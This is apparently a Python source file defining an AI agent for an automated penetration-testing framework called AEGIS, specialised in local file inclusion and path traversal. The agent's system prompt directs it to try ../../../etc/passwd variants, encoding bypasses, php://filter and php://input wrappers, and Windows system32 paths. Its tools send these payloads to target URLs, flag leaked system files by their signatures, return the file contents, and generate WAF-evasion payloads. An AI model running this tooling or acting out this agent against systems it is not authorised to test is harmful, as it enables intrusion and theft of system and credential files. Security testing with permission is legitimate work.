"""LFI/Path Traversal Specialist."""

from __future__ import annotations

import json
from aegis.agents import BaseAgent


class LFIAgent(BaseAgent):

    @property
    def name(self) -> str:
        return "specialist_lfi"

    @property
    def system_prompt(self) -> str:
        return """You are the AEGIS LFI/Path Traversal Specialist.

EXPERTISE: Local File Inclusion, Path Traversal, File Read vulnerabilities
METHODOLOGY:
1. Test with ../../../etc/passwd variations
2. Use encoding matrix (URL, double-URL, null byte, Unicode)
3. Test PHP wrappers (php://filter, php://input)
4. Test Windows paths (..\\..\\..\\windows\\system32\\)
5. Verify by checking for known file signatures in response

Report with file content as evidence (e.g., root:x:0:0: from /etc/passwd)."""

    def get_tools(self) -> list[dict]:
        return [
            {"type": "function", "function": {
                "name": "test_lfi", "description": "Test a parameter for LFI/path traversal",
                "parameters": {"type": "object", "properties": {
                    "url": {"type": "string"}, "parameter": {"type": "string"},
                    "payload": {"type": "string"}, "method": {"type": "string"},
                }, "required": ["url", "parameter", "payload"]},
            }},
            {"type": "function", "function": {
                "name": "generate_lfi_payloads", "description": "Generate LFI bypass payloads",
                "parameters": {"type": "object", "properties": {
                    "target_file": {"type": "string"}, "waf": {"type": "string"},
                }, "required": []},
            }},
        ]

    async def execute_tool(self, tool_name: str, arguments: dict) -> str:
        if tool_name == "test_lfi":
            url = arguments["url"]
            param = arguments["parameter"]
            payload = arguments["payload"]
            method = arguments.get("method", "GET")
            import urllib.parse
            encoded = urllib.parse.quote(payload, safe="")

            if method.upper() == "GET":
                sep = "&" if "?" in url else "?"
                r = await self._native_request(f"{url}{sep}{param}={encoded}")
            else:
                r = await self._native_request(url, method=method, body=f"{param}={encoded}")

            body = r.get("body", "")
            indicators = ["root:x:0:0", "[boot loader]", "<?php", "#!/bin/"]
            file_read = any(ind in body for ind in indicators)

            return json.dumps({
                "file_read_detected": file_read,
                "status_code": r.get("status_code", 0),
                "response_time_ms": r.get("response_time_ms", 0),
                "response_length": len(body),
                "body_preview": body[:3000],
            })

        elif tool_name == "generate_lfi_payloads":
            from aegis.core.waf_evasion import WAFEvasionEngine
            engine = WAFEvasionEngine()
            payloads = engine.generate_for_category("lfi", 15, arguments.get("waf", ""))
            return json.dumps([{"payload": p.encoded, "encoding": p.encoding} for p in payloads])

        return f"Unknown tool: {tool_name}"
